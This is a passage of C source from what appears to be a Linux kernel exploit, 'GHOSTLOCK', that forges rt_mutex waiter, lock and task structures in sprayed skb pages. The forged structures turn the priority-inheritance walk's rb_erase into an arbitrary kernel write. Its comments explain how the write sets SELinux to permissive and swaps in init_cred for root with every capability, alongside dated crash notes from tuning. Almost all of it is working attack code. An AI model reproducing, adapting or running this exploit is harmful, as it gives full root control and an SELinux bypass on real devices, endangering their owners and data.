 * removes that dependency entirely.  Default 0 = the old real-owner path. */
static int fake_owner_enabled(void) {
  const char *e = getenv("GHOSTLOCK_FAKE_OWNER");
  return e && *e && strcmp(e, "0") != 0;
}

pid_t clone_child(void) {
  pid_t child = SYSCHK(syscall(SYS_clone, SIGCHLD, NULL, NULL, NULL, 0));
  if (child == 0) {
    SYSCHK(prctl(PR_SET_PDEATHSIG, SIGKILL));
    if (getppid() == 1) {
      _exit(0);
    }
    pin_to_core(CORE);
    for (;;) {
      pause();
    }
  }
  return child;
}

pid_t clone_leak_child(void) {
  pid_t child = SYSCHK(syscall(SYS_clone, SIGCHLD, NULL, NULL, NULL, 0));
  if (child == 0) {
    kernelsnitch_find_collisions(ks);
    exit(0);
  }
  return child;
}

int open_memfd(pid_t child) {
  char path[64];
  snprintf(path, sizeof(path), "/proc/%d/mem", child);
  return SYSCHK(open(path, O_RDONLY));
}

void kill_child(pid_t child) {
  if (child <= 0) {
    return;
  }
  SYSCHK(kill(child, SIGKILL));
  SYSCHK(waitpid(child, NULL, 0));
}

void close_reclaim_sockets(void) {
  for (int p = 0; p < reclaim_pairs; p++) {
    for (int i = 0; i < 2; i++) {
      if (reclaim_sv[p][i] >= 0) {
        close(reclaim_sv[p][i]);
        reclaim_sv[p][i] = -1;
      }
    }
  }
  for (int p = 0; p < presteal_pairs; p++) {
    for (int i = 0; i < 2; i++) {
      if (presteal_sv[p][i] >= 0) {
        close(presteal_sv[p][i]);
        presteal_sv[p][i] = -1;
      }
    }
  }
  presteal_pairs = 0;
  reclaim_pairs = 0;
}

void close_ctx_memfds(struct mm_ctx *ctx) {
  for (size_t i = 0; i < ctx->mm_cnt; i++) {
    if (ctx->memfds[i] > 0) {
      close(ctx->memfds[i]);
      ctx->memfds[i] = -1;
    }
  }
}

void free_ctx_storage(struct mm_ctx *ctx) {
  free(ctx->childs);
  free(ctx->memfds);
  ctx->childs = NULL;
  ctx->memfds = NULL;
  ctx->mm_cnt = 0;
}

void cleanup_page_prepare_state(void) {
  close_ctx_memfds(&prepare_ctx);
  close_ctx_memfds(&spray_ctx);
  close_ctx_memfds(&pre_ctx);
  close_ctx_memfds(&post_ctx);
  if (memfd_leak > 0) {
    close(memfd_leak);
    memfd_leak = -1;
  }
  free_ctx_storage(&prepare_ctx);
  free_ctx_storage(&spray_ctx);
  free_ctx_storage(&pre_ctx);
  free_ctx_storage(&post_ctx);
  free(skb_buf);
  skb_buf = NULL;
}

int clone_memfd(void) {
  pid_t child = clone_child();
  int fd = open_memfd(child);
  kill_child(child);
  return fd;
}

void prepare_ctxs(void) {
  /* 16 slabs of headroom: each still-full slab can be poked once to produce a
   * full->partial transition, and a burst needs >=8 of them to drain the
   * per-CPU partial list (cpu_partial is 6 for a 1 KiB object). */
  prepare_ctx.mm_cnt = 16 * mm_objs_per_slab;
  prepare_ctx.childs = calloc(sizeof(pid_t), prepare_ctx.mm_cnt);
  prepare_ctx.memfds = calloc(sizeof(int), prepare_ctx.mm_cnt);

  spray_ctx.mm_cnt = (1 + MM_PARTIALS) * mm_objs_per_slab;
  spray_ctx.childs = calloc(sizeof(pid_t), spray_ctx.mm_cnt);
  spray_ctx.memfds = calloc(sizeof(int), spray_ctx.mm_cnt);

  /* The pre/post groups bracket child_leak with *contiguous* allocations.
   * Whichever slab child_leak lands in, its 16 objects are a run of 16
   * consecutive allocations, so a window of 2*objs_per_slab on each side
   * covers them all: freeing pre+post then drops that slab's inuse to zero
   * whatever the per-cpu slab phase was. */
  pre_ctx.mm_cnt = 2 * mm_objs_per_slab;
  pre_ctx.childs = calloc(sizeof(pid_t), pre_ctx.mm_cnt);
  pre_ctx.memfds = calloc(sizeof(int), pre_ctx.mm_cnt);

  post_ctx.mm_cnt = 2 * mm_objs_per_slab;
  post_ctx.childs = calloc(sizeof(pid_t), post_ctx.mm_cnt);
  post_ctx.memfds = calloc(sizeof(int), post_ctx.mm_cnt);
}

/* Off by default: see the regression note at the copy site in
 * prepare_skb_payload(). */
static int cred_copy_enabled(void) {
  static int v = -1;
  if (v < 0) {
    const char *e = getenv("GHOSTLOCK_INIT_CRED_COPY");
    v = (e && *e && strcmp(e, "0") != 0);
  }
  return v;
}

int prepare_skb_payload(uintptr_t base) {
  memset(skb_buf, 0, SKB_SEND_SIZE);
  /* GL_NO_PAYLOAD=1: ship an all-zero frag page. An empty waiters tree makes
   * rb_erase() bail at "*tmp != node", so the PI walk sees nothing crafted.
   * The point is purely to separate "my crafted waiter crashes the walk" from
   * "the reclaim/spray itself breaks the machine". */
  if (getenv("GL_NO_PAYLOAD")) {
    return 1;
  }

  int tcp = tcp_route_selected();
  long long payload_delta = tcp ? 0 : SKB_DATA_DELTA;
  size_t chunk_bias = tcp ? 0xe80 : (size_t)SKB_FRAG_BIAS;
  size_t fake_task_off = tcp ? TCP_FAKE_TASK_OFF : (size_t)FAKE_TASK_OFF;

  uintptr_t payload_base = base + payload_delta;

  fake_lock = payload_base + (g_route_slot ? LOCK2_OFF : LOCK_OFF);
  fake_w0 = payload_base + W0_OFF;
  fake_task = payload_base + fake_task_off;
  /* slot 1: the second route tree in the same page (see LOCK2_OFF). */
  fake_lock2 = payload_base + LOCK2_OFF;
  fake_w02   = payload_base + W02_OFF;
  fake_task2 = payload_base + FAKE_TASK2_OFF;
  fake_fops = payload_base + FOPS_TABLE_OFF;
  /* EXPERIMENT (round153): see select_route_slot().  The FIRST route of every
   * stage takes fake_lock from here, so the override must live here too.
   * GHOSTLOCK_LOCK_ZERO keeps the page's own (fresh, all-zero) lock instead --
   * see the note at the S_LOCK writer below and config.h. */
  if (!GL_ON("GHOSTLOCK_LOCK_ZERO")) {
    const char *lm = getenv("GHOSTLOCK_LOCK_MM");
    if (lm && *lm) {
      uintptr_t lk = lock_mm_addr();
      if (lk && g_route_slot == 0) {
        fake_lock = lk;
        fake_lock2 = lk;
        pr_warning("lock override: fake_lock=%016zx (= %s + 0x330)\n",
                   (size_t)fake_lock,
                   (getenv("GHOSTLOCK_LOCK_SRC") && strcmp(getenv("GHOSTLOCK_LOCK_SRC"), "initmm") == 0)
                       ? "init_mm(linear, rb_leftmost=0 by construction)" : "leaked mm");
      } else if (lk) {
        pr_warning("lock override SKIPPED for route slot %d -- keeping the page's "
                   "own LOCK2_OFF lock: sharing slot 0's lock across two walks "
                   "trips BUG_ON(w->lock != lock) at rtmutex_common.h:118 "
                   "(measured 2026-10-15, wq2)\n",
                   g_route_slot);
      }
    }
  } else {
    pr_warning("lock override: fake_lock=%016zx (= page + LOCK_OFF, zero tree/owner)\n",
               (size_t)fake_lock);
  }
  fake_dst = pselect_custom_write ? pselect_custom_target : 0;
  if (pselect_custom_write) {
    if (pselect_child_node) {
      if (pselect_custom_write == 2) {
        /* W2 value.
         *  - GHOSTLOCK_SYNTH_CRED=1 (upstream model, ported): install the
         *    synthetic cred we just wrote into this page.  Its kernel address
         *    is payload_base + CRED_COPY_OFF -- the same address fill_init_cred_copy()
         *    populated (fake_fops already records it for mode 2).  The relink
         *    collateral then lands inside our page, so no init_cred repair and
         *    no real_cred second write are required.
         *  - default 0: the live init_cred (the old path). */
        fake_right = synth_cred_enabled()
                         ? payload_base + (tcp ? TCP_CRED_COPY_OFF : CRED_COPY_OFF)
                         : data_addr(g_init_cred_image);
      } else {
        /* W1 targets the initialized page at base+0x100. */
        fake_right = base + 0x100;
      }
    } else {
      fake_right = 0;  /* leaf: write 0 */
    }
    fake_left = 0;
    if (pselect_custom_write == 2) {
      fake_fops = payload_base + (tcp ? TCP_CRED_COPY_OFF : CRED_COPY_OFF);
    }
    /* Value override.  A verbatim init_cred *copy* is not enough: the static
     * initializer in vmlinux has cred->security == NULL, and the running
     * kernel only fills that pointer in for the real init_cred during
     * security_init -- a child handed our copy dies in
     * selinux_file_permission() the first time it touches a file
     * (observed 2026-09-29).  Pointing at the *live* init_cred gives a fully
     * populated cred: uid/gid/euid 0, every capability, and a valid security
     * blob.  The route lands fine when it runs early (GHOSTLOCK_SKIP_W1=1),
     * which is the configuration this override is meant for. */
    /* Role-swapped W2: rb_erase arm A performs `*(value + 8) = target`, so
     * main.c can hand us the ADDRESS in fake_right and the DATA in
     * pselect_custom_target. */
    if (g_fake_right_override) fake_right = g_fake_right_override;
    {
      const char *ve = getenv("GHOSTLOCK_W2_VALUE");
      if (ve && *ve) {
        if (strcmp(ve, "initcred") == 0) {
          fake_right = data_addr(g_init_cred_image);
          pr_info("W2 value override -> live init_cred %016zx\n",
                  (size_t)fake_right);
        } else if (ve[0] == '0' && (ve[1] == 'x' || ve[1] == 'X')) {
          fake_right = (uintptr_t)strtoull(ve, NULL, 16);
        }
      }
    }
    /* The leaf payload puts target-8 in the node's rb_parent_color: the
     * 0x...798 arm computes its store address as rb_parent_color + 0x08, so
     * a node with rb_left == 0 stores rb_right exactly at target.  Upstream
     * carried this assignment; it went missing in this tree and every W1
     * payload then shipped pc = 0, which is the "parentless" case that
     * corrupts the waiters root. */
    fake_parent = pselect_custom_target - 8;
  }

  /* ----------------------------------------------------------------
   * rb_erase dispatch on this build (aarch64, 5.15.144-dace), with x8/x9
   * loaded as ldp x8, x9, [node, #0x8]  i.e. x8 = rb_right@0x08,
   * x9 = rb_left@0x10:
   *
   *   cbz x9, 0x...798   rb_left  == 0  -> single store of rb_right
   *   cbz x8, 0x...7c4   rb_right == 0  -> *(rb_left) = rb_parent_color
   *   (fall through)                      substitute loop
   *
   * The payload feeds whichever node the walk erases and is chosen so that
   * BOTH of the two erases a forged waiter can hit stay well behaved:
   *
   *   tree_entry (erased from lock->waiters)  = { pc = 1, right = 0, left = 0 }
   *     rb_left 0 -> the 0x...798 arm, and parent = 1 & ~3 == 0 so it takes
   *     0x...860 and performs  *(root) = rb_right = 0.  That is the correct
   *     "I am the only node, empty the tree" result and it never staples a
   *     pointer into root->rb_node -- which is what hung earlier runs.
   *
   *   pi_tree_entry (erased from task->pi_waiters)
   *     = { pc = value, right = 0, left = target }
   *     rb_left target != 0 and rb_right 0 -> the 0x...7c4 arm:
   *       str x10, [x9]   =>  *(target) = value
   *     and because parent == value == base+0x100 lives inside our own
   *     sprayed page, the relink store that follows writes into our page
   *     rather than into anything the kernel cares about.
   *
   * value = base + 0x100 is a page address whose little-endian bytes are
   *   00 01 <base[2]> ...
   * so the 64-bit store lands
   *   target+0 = 0x00 -> selinux_state.enforcing   = 0   (permissive)
   *   target+1 = 0x01 -> selinux_state.checkreqprot= 1
   *   target+2 = base[2] -> selinux_state.initialized, which MUST be odd
   * (a false "initialized" makes every SID lookup fail) -- that is the check
   * prepare_good_kernel_page() performs.  Verified against this image's BTF:
   *   struct selinux_state (0x88): enforcing@0x00 checkreqprot@0x01
   *                                initialized@0x02 policycap@0x03
   * and against sel_read_enforce()/sel_write_enforce(), which touch byte 0
   * with ldarb/strb.
   * ---------------------------------------------------------------- */
  uintptr_t write_dst  = fake_dst;   /* node->rb_left, child-node destination */
  uintptr_t write_left = fake_left;  /* node->rb_right, leaf arm value */
  /* the 6.6 (non-compact) layout still keys off the old names */
  uintptr_t write_pc = fake_parent;
  uintptr_t write_right = fake_right;
  /* Direct-map aliases (data_addr) resolve to the same physical pages and 
   * are dereferenceable on every SoC — the tcp route already uses SLIDE_INIT_TASK 
   * the same way for the on-stack waiter. */
  /* The forged waiter's own task field.  It has nothing to do with rb_left
   * (the destination) -- those are separate words -- so this choice only
   * decides what remove_waiter() hands to wake_up_state() and
   * put_task_struct().  init_task is a static structure that has never been
   * scheduled, so waking it perturbs the scheduler; a leaked, currently
   * running task is on a runqueue already and those two calls are then
   * ordinary refcount bumps. */
  /* The lock OWNER is not a passive field: rt_mutex_adjust_prio_chain boosts
   * it, i.e. it rewrites owner->pi_waiters / ->pi_blocked_on in place.  Two
   * walks that share an owner therefore crash the second one (measured:
   * rt_mutex_adjust_prio_chain+0xfa8 dereferencing walk 1's stale waiter).
   * Every walk gets its own real task, and which pair is used is settable at
   * runtime (set_route_owners) because the stages run in sequence:
   *   W1  -> (leaked current, init_task)          (only slot 0 is used)
   *   W2  -> (init_task, child_task)              (neither touched by W1)
   */
  uint64_t waiter_task, waiter_task2;
  if (g_route_owner[0]) {
    waiter_task = g_route_owner[0];
    waiter_task2 = g_route_owner[1] ? g_route_owner[1] : (uintptr_t)SLIDE_INIT_TASK;
  } else if (g_owner_count >= 2) {
    /* rotate: slot 0 and slot 1 of this page, then the next page gets the next
     * pair -- see the OWNER POOL comment above for why none may repeat */
    waiter_task  = g_owner_pool[g_walk_seq % g_owner_count];
    waiter_task2 = g_owner_pool[(g_walk_seq + 1) % g_owner_count];
    g_walk_seq += 2;
  } else {
    waiter_task  = g_leaked_current ? g_leaked_current : (uintptr_t)SLIDE_INIT_TASK;
    waiter_task2 = (uintptr_t)SLIDE_INIT_TASK;
  }
  uint64_t task_group = SLIDE_ROOT_TASK_GROUP;
  uint64_t pi_top_task = SLIDE_INIT_TASK;
  if (waiter_task == waiter_task2) {
    pr_warning("slot1 owner == slot0 owner (%016zx); walk 2 will follow a "
               "stale PI link -- set GHOSTLOCK_TASK_LEAK=1 or use "
               "set_route_owners()\n", (size_t)waiter_task);
  }

  /* LOCK_MM COMPLETENESS -- the `task` half of the same idea as fake_lock.
   *
   * The mcast stamp writes `waiter+0x30 = fake_task` (fops.c:704), and
   * fake_task is a PAGE address, so the PI walk's
   *     try_to_wake_up(top_waiter->task) -> spin_lock(task->pi_lock)
   * dereferences the payload page at +FAKE_TASK_OFF+0x884 whether or not the
   * reclaim actually won that page.  Measured 2026-10-12 (LOCK_MM +
   * GHOSTLOCK_WITNESS_GATE=0):
   *     Internal error: BRK handler ...
   *     pc : queued_spin_lock_slowpath+0x308   lr : try_to_wake_up+0x404
   *     x0 : <page>+0x1b04  (= page + FAKE_TASK_OFF + 0x884 = fake_task->pi_lock)
   * The page TEMPLATE already uses a real task here (S_TASKP), so under LOCK_MM
   * make the stamp agree: point `fake_task` at the same owner-pool task and the
   * payload page stops being dereferenced at all. */
  g_lock_mm_task[0] = waiter_task;
  g_lock_mm_task[1] = waiter_task2;
  if (!GL_ON("GHOSTLOCK_LOCK_ZERO")) {
    const char *lm = getenv("GHOSTLOCK_LOCK_MM");
    if (lm && *lm) {
      fake_task  = waiter_task;
      fake_task2 = waiter_task2;
      pr_warning("task override: fake_task=%016zx fake_task2=%016zx "
                 "(real owner-pool tasks)\n",
                 (size_t)fake_task, (size_t)fake_task2);
    }
  }

  /* DIAGNOSTICS (2026-10-13) -- WHICH LOTTERY ARE WE BETTING ON?
   *
   * `waiter->task` has two possible sources and they fail in DIFFERENT places,
   * but a run recorded neither, so a BRK could not be attributed afterwards:
   *
   *   * page-planted fake task (upstream's design): the walk touches
   *     <page> + FAKE_TASK_OFF + task_pi_lock.  If the reclaim MISSED, that
   *     address is arbitrary memory  ->  queued_spin_lock_slowpath BRK.
   *   * real owner task (what GHOSTLOCK_LOCK_MM swaps in): the walk touches
   *     <task> + task_pi_lock.  If perf_find_task() returned a FALSE POSITIVE,
   *     that address is arbitrary too  ->  the same BRK signature.
   *
   * Print everything needed to tell the two apart from the ramoops `x0` alone:
   * the page we are betting on, the picked tasks, and each one's provenance. */
  pr_info("owner diag: src=%s route_owner=[%016zx %016zx] pool_count=%d "
          "walk_seq=%d leaked_current=%016zx\n",
          g_route_owner[0] ? "route_owner"
                           : (g_owner_count >= 2 ? "pool" : "leaked"),
          (size_t)g_route_owner[0], (size_t)g_route_owner[1],
          g_owner_count, g_walk_seq, (size_t)g_leaked_current);
  pr_info("owner diag: pool=[%016zx %016zx %016zx %016zx "
          "%016zx %016zx %016zx %016zx]\n",
          (size_t)g_owner_pool[0], (size_t)g_owner_pool[1],
          (size_t)g_owner_pool[2], (size_t)g_owner_pool[3],
          (size_t)g_owner_pool[4], (size_t)g_owner_pool[5],
          (size_t)g_owner_pool[6], (size_t)g_owner_pool[7]);
  pr_info("owner diag: picked task=%016zx task2=%016zx payload_base=%016zx "
          "FAKE_TASK_OFF=%#x FAKE_TASK2_OFF=%#x  => walk touches "
          "task+pi_lock(real) or page+%#x(planted)\n",
          (size_t)waiter_task, (size_t)waiter_task2, (size_t)payload_base,
          (unsigned)FAKE_TASK_OFF, (unsigned)FAKE_TASK2_OFF,
          (unsigned)(FAKE_TASK_OFF + (unsigned)FAKE_TASK_PI_LOCK_OFF));
  log_sync();

  /* init_task re-walk: WARN, never refuse by default.
   *
   * A guard that refused a second walk through init_task was added and then
   * measured WRONG the same evening: W1's first attempt walked init_task, that
   * attempt did not land, and every retry was then refused -- 12/12 prepare
   * retries, "heap spray failed", w1_landed=0 -- turning a probabilistic
   * failure into a deterministic one (the historical baseline is W1 10/10, with
   * free re-walks).  A check that is right in theory but worse in practice is a
   * regression, so the guard is opt-in: GHOSTLOCK_INIT_TASK_ONCE=1. */
  if (waiter_task == (uintptr_t)SLIDE_INIT_TASK ||
      waiter_task2 == (uintptr_t)SLIDE_INIT_TASK) {
    g_init_task_pending = 1;
    const char *e = getenv("GHOSTLOCK_INIT_TASK_ONCE");
    if (e && *e && strcmp(e, "0") != 0 && g_init_task_walked) {
      pr_warning("owner pool can only offer init_task again and it was already "
                 "walked this run (GHOSTLOCK_INIT_TASK_ONCE=1) -- refusing\n");
      return 0;
    }
  }

  int compact = active_offsets && active_offsets->compact_waiter;

  /* Which pi_tree arrangement to ship.  The authority (upstream main and the
   * very-not-stable-dev payload_builder.cpp::encode_compact_waiter) uses the
   * list shape when a value is written: {pc = value, right = 0, left = target}.
   * Its rb_erase 0x...7c4 arm then performs *(rb_left) = rb_parent_color, i.e.
   * *(target) = value -- the arbitrary write.  GHOSTLOCK_W1_UPSTREAM_SHAPE=0
   * restores PeronGH's leaf shape ({pc = target-8, right = value, left = 0})
   * for A/B only; that shape reaches the same store through 0x...798 but leaves
   * rb_left == 0 out of caution. */
  int upstream_shape = 1;
  {
    const char *e = getenv("GHOSTLOCK_W1_UPSTREAM_SHAPE");
    if (e && *e && strcmp(e, "0") == 0) upstream_shape = 0;
  }

  /* Echo the three words rb_erase() will act on.  On this build they decide
   * everything: rb_left != 0 && rb_right == 0 is the only combination that
   * reaches 0xffffffc008a457c4 and performs *(rb_left) = rb_parent_color, and
   * a rb_parent_color with its low two bits set makes that same path write a
   * real parent pointer over the value right afterwards. */
  pr_info("payload waiter@%016zx compact=%d child=%d value=%016zx "
          "target=%016zx\n",
          (size_t)fake_w0, compact, pselect_child_node,
          (size_t)write_right, (size_t)pselect_custom_target);
  if (compact) {
    pr_info("  tree_entry = {pc=1 right=0 left=0} -> 0x...860 *(root)=0\n");
    if (upstream_shape && write_right) {
      pr_info("  pi_tree    = {pc=%016zx right=0 left=%016zx} -> 0x...7c4 "
              "*(target)=value  [upstream shape]\n",
              (size_t)write_right, (size_t)pselect_custom_target);
    } else {
      pr_info("  pi_tree    = {pc=%016zx right=%016zx left=%016zx} -> "
              "0x...798 *(target)=value  [perongh shape]\n",
              (size_t)write_pc, (size_t)write_right, (size_t)write_left);
    }
    if (write_right) {
      pr_info("  store bytes: %02x %02x %02x (enforcing/checkreqprot/"
              "initialized)\n",
              (unsigned)(write_right & 0xff),
              (unsigned)((write_right >> 8) & 0xff),
              (unsigned)((write_right >> 16) & 0xff));
    }
  } else {
    pr_info("payload non-compact pi_tree_entry pc=%016zx right=%016zx "
            "left=%016zx\n",
            (size_t)write_pc, (size_t)write_right, (size_t)write_left);
  }

  /* One frag page per send: buffer offset SKB_LINEAR_PREFIX+k*frag maps to
   * page offset k*frag, so every object below must stay inside one page. */
  for (size_t chunk = 0; chunk < SKB_FRAG_SIZE * SKB_FRAG_COUNT;
       chunk += SKB_FRAG_SIZE) {
    unsigned char *p = skb_buf + chunk_bias + chunk;

    /* Optional init_cred copy at page offset 0x100.  DEFAULT OFF.
     * Regression note (2026-09-29): unconditionally writing 192 bytes here
     * coincided with W1 degrading from ~8/9 to 0/3 -- the low page region is
     * reasoned about by prepare_good_kernel_page() and by the walk, so it is
     * not scratch space.  Only a W2 run that explicitly sets
     * GHOSTLOCK_INIT_CRED_COPY=1 gets it. */
    if (cred_copy_enabled()) {
      for (size_t ci = 0; ci < GL_INIT_CRED_QWORDS; ci++)
        put64(p, 0x100 + ci * 8, GL_INIT_CRED[ci]);
      /* cred->security (+0x78) is NULL in the verbatim copy -- only the
       * running kernel's own init_cred gets it filled in during
       * security_init(), and a swapped-in child dies in
       * selinux_file_permission() on its first file syscall without it
       * (observed 2026-09-29, pstore pc=selinux_file_permission).
       * Point it at a page-local synthetic task_security_struct instead:
       * osid = sid = SECINITSID_KERNEL(1).  With SELinux permissive every
       * denial is allowed anyway, so a synthetic SID is sufficient. */
      put64(p, 0x100 + 0x78, base + 0x200);
      put64(p, 0x200 + 0x00, 0x0000000100000001ULL);  /* osid=1, sid=1 */
      put64(p, 0x200 + 0x08, 0);
      put64(p, 0x200 + 0x10, 0);
      put64(p, 0x200 + 0x18, 0);
    }

    /* Use runtime offsets for 6.1 compact; target.h constants for 6.6. */
    uint32_t ft_prio_off       = compact ? active_offsets->task_prio
                                         : FAKE_TASK_PRIO_OFF;
    uint32_t ft_nprio_off      = compact ? active_offsets->task_normal_prio
                                         : FAKE_TASK_NORMAL_PRIO_OFF;
    uint32_t ft_tg_off         = compact ? active_offsets->task_sched_task_group
                                         : FAKE_TASK_TASK_GROUP_OFF;
    uint32_t ft_pi_lock_off    = compact ? active_offsets->task_pi_lock
                                         : FAKE_TASK_PI_LOCK_OFF;
    uint32_t ft_pi_wait_off    = compact ? active_offsets->task_pi_waiters
                                         : FAKE_TASK_PI_WAITERS_OFF;
    uint32_t ft_pi_top_off     = compact ? active_offsets->task_pi_top_task
                                         : FAKE_TASK_PI_TOP_TASK_OFF;
    uint32_t ft_pi_blocked_off = compact ? active_offsets->task_pi_blocked_on
                                         : FAKE_TASK_PI_BLOCKED_ON_OFF;


    /* TWO INDEPENDENT ROUTE TREES PER FRAG PAGE (see LOCK2_OFF in target.h).
     * A single walk is destructive here: rt_mutex_dequeue/enqueue rewrite
     * &lock->waiters.rb_node and rb_leftmost, and the erase consumes the
     * entry, so a second pass over the same lock trips rt_mutex_top_waiter()
     * BUG_ON (observed: rtmutex_common.h:118, Comm: gl87).  This device
     * grants one successful mcast route per boot, so the second shot of a
     * two-write sequence must reuse this page -- hence a byte-identical
     * duplicate of the lock/waiter/task triple at a different offset. */
    for (int slot = 0; slot < 2; slot++) {
      unsigned S_LOCK = slot ? (unsigned)LOCK2_OFF : (unsigned)LOCK_OFF;
      unsigned S_W0   = slot ? (unsigned)W02_OFF   : (unsigned)W0_OFF;
      size_t   S_TASK = slot ? (size_t)FAKE_TASK2_OFF : (size_t)fake_task_off;
      uintptr_t S_LOCKP = payload_base + S_LOCK;
      uintptr_t S_W0P   = payload_base + S_W0;
      uintptr_t S_TASKP = slot ? waiter_task2 : waiter_task;
      /* LOCK_MM: the lock the route actually stamps into the waiter is
       * `fake_lock` (see fops.c: `waiter+0x38 = fake_lock`), and under LOCK_MM
       * that is the leaked mm + 0x330 -- NOT this page.  The page's own waiter
       * template must therefore name the SAME address: rt_mutex_top_waiter()
       * asserts `waiter->lock == lock` (rtmutex_common.h:118), and a template
       * still pointing at the page trips it the next time the task's PI state is
       * walked (signature rt_mutex_adjust_prio_chain+0x14ac, measured
       * 2026-10-12 right after walk#2 landed and walk#3's consumer fired
       * sched_setattr).  Off unless GHOSTLOCK_LOCK_MM=1. */
      uintptr_t S_LOCK_EFF = S_LOCKP;
      if (!GL_ON("GHOSTLOCK_LOCK_ZERO")) {
        const char *lm = getenv("GHOSTLOCK_LOCK_MM");
        if (lm && *lm) {
          uintptr_t lk = lock_mm_addr();
          /* SLOT 1 MUST KEEP ITS OWN PAGE LOCK.  LOCK_MM's whole point is a
           * known-address rt_mutex_base, but ONE WALK IS DESTRUCTIVE:
           * rt_mutex_dequeue/enqueue rewrite &lock->waiters.rb_node and
           * rb_leftmost and the erase consumes the entry, so a second pass over
           * the SAME lock trips rt_mutex_top_waiter()'s
           * BUG_ON(w->lock != lock) -- rtmutex_common.h:118.
           * Measured 2026-10-15 (wq2): walk#2 and walk#3 both stamped
           * fake_lock=<leaked mm>+0x330, and the box died on walk#3's consumer
           * with exactly that BUG.  The page already carries a byte-identical
           * duplicate triple at LOCK2_OFF / W02_OFF / FAKE_TASK2_OFF for
           * precisely this reason (see the note above the loop), so only the
           * FIRST route of a stage borrows the mm lock. */
          if (lk && slot == 0) S_LOCK_EFF = lk;
        }
      }
          /* GHOSTLOCK_LOCK_ZERO: the page's lock IS the walk's fake_lock here,
           * so its waiters tree must be EMPTY and its owner NULL -- exactly
           * init_mm+0x330's shape (measured clean on walk#1, shot im1).  The
           * shipped default instead links rb_node/rb_leftmost at the page's
           * waiter template (S_W0P) and names a real task as owner, which is
           * what keeps the PI chain walking past our stamped waiter into
           * garbage (`waiter->lock == 0`, rt_mutex_adjust_prio_chain+0x1b0). */
          if (GL_ON("GHOSTLOCK_LOCK_ZERO")) {
            put32(p, S_LOCK + 0x00, 0);   /* wait_lock  */
            put64(p, S_LOCK + 0x08, 0);   /* rb_node   -> empty tree */
            put64(p, S_LOCK + 0x10, 0);   /* rb_leftmost -> no top waiter */
            put64(p, S_LOCK + 0x18, 0);   /* owner -> NULL: the chain ends */
          } else {
          put32(p, S_LOCK + 0x00, 0);
          put64(p, S_LOCK + 0x08, S_W0P);
          put64(p, S_LOCK + 0x10, S_W0P);
          /* Lock OWNER.
           *  - GHOSTLOCK_FAKE_OWNER=1 (upstream model, ported): our own crafted
           *    task_struct in this page, low bit set exactly as upstream ships
           *    it.  The PI walk's boost then writes into our page -- no real
           *    task is touched, so no owner pool is needed and init_task can
           *    never be walked (which is what made W1 unstable in the app
           *    domain).  The body written below (usage/prio/pi_lock/pi_waiters/
           *    task_group/pi_top_task/pi_blocked_on) is what keeps that walk
           *    off a NULL deref.
           *  - default 0: the old real-task owner. */
          put64(p, S_LOCK + 0x18,
                fake_owner_enabled() ? (uintptr_t)((payload_base + S_TASK) | 1)
                                     : S_TASKP);
          }

          if (compact) {
            /* tree_entry: pc = 1 makes rb_parent_color & ~3 == 0, so an erase out
             * of lock->waiters takes 0x...860 and sets *(root) = rb_right = 0
             * instead of writing a pointer into root->rb_node. */
            put64(p, S_W0 + 0x00, 1);           /* tree_entry.rb_parent_color */
            put64(p, S_W0 + 0x08, 0);           /* tree_entry.rb_right */
            put64(p, S_W0 + 0x10, 0);           /* tree_entry.rb_left */
            if (upstream_shape && write_right) {
              /* YuKongA's child-node arrangement: pc = value, right = 0, left =
               * target.  The 0x...7c4 arm then stores value at target and its
               * relink lands inside our own page (because parent == value).  Kept
               * only for A/B: rb_left == target makes the node a bad citizen in
               * task->pi_waiters, where rb_first() walks rb_left and will follow
               * that pointer straight into selinux_state and then off the map.
               * That is the panic this build hit on dace. */
              put64(p, S_W0 + 0x18, write_right); /* pi_tree.rb_parent_color */
              put64(p, S_W0 + 0x20, 0);           /* pi_tree.rb_right */
              put64(p, S_W0 + 0x28, write_dst);   /* pi_tree.rb_left = target */
            } else {
              /* PeronGH's arrangement, used by the Write-1-only build: pc =
               * target-8, right = value, left = 0.  rb_left == 0 keeps the node on
               * the 0x...798 arm, whose single store is
               *     str rb_right, [rb_parent_color + 0x08]
               * i.e. value at target; and because the node is childless in BOTH
               * trees, no traversal can leave it.  leaf mode (value 0) is the same
               * shape, so one formulation covers both. */
              put64(p, S_W0 + 0x18, write_pc);    /* pi_tree.rb_parent_color */
              put64(p, S_W0 + 0x20, write_right); /* pi_tree.rb_right */
              put64(p, S_W0 + 0x28, write_left);  /* pi_tree.rb_left = 0 */
            }
            put64(p, S_W0 + 0x30, S_TASKP); /* task */
            put64(p, S_W0 + 0x38, S_LOCK_EFF); /* lock (mm+0x330 under LOCK_MM) */
            put32(p, S_W0 + 0x40, 0);           /* wake_state */
            put32(p, S_W0 + 0x44, FAKE_WAITER_PRIO); /* prio */
            put64(p, S_W0 + 0x48, 0);           /* deadline */
            put64(p, S_W0 + 0x50, 0);           /* ww_ctx */
          } else {
            /* 6.6 rt_mutex_waiter with rb_node tree/pi_tree */
            put64(p, S_W0 + 0x00, 1);
            put64(p, S_W0 + 0x08, 0);
            put64(p, S_W0 + 0x10, 0);
            put32(p, S_W0 + FAKE_WAITER_TREE_PRIO_OFF, FAKE_WAITER_PRIO);
            put64(p, S_W0 + FAKE_WAITER_TREE_DEADLINE_OFF, 0);
            put64(p, S_W0 + FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x00, write_pc);
            put64(p, S_W0 + FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x08, write_right);
            put64(p, S_W0 + FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x10, write_left);
            put32(p, S_W0 + FAKE_WAITER_PI_TREE_PRIO_OFF, FAKE_WAITER_PRIO);
            put64(p, S_W0 + FAKE_WAITER_PI_TREE_DEADLINE_OFF, 0);
            put64(p, S_W0 + FAKE_WAITER_TASK_OFF, S_TASKP);
            put64(p, S_W0 + FAKE_WAITER_LOCK_OFF, S_LOCK_EFF);
            put32(p, S_W0 + FAKE_WAITER_WAKE_STATE_OFF, 0);
            put64(p, S_W0 + FAKE_WAITER_WW_CTX_OFF, 0);
          }
          /* GHOSTLOCK_FAKE_TASK_FILL=1 (2026-10-16 field mapper): fill the WHOLE
           * fake task body with probe markers before the explicit fields go in.
           * Same trick that worked on the stamp: with a mostly-zero task the
           * kernel's copy into its stack local is content-dependent and the walk
           * never reaches our words, so it dereferences whatever the slab happened
           * to hold and we learn nothing.  With markers, the first field the walk
           * dereferences faults at 0xDEAD0000|(off>>3) and NAMES ITSELF.  The
           * explicit fields below are written afterwards and win. */
          if (getenv("GHOSTLOCK_FAKE_TASK_FILL") &&
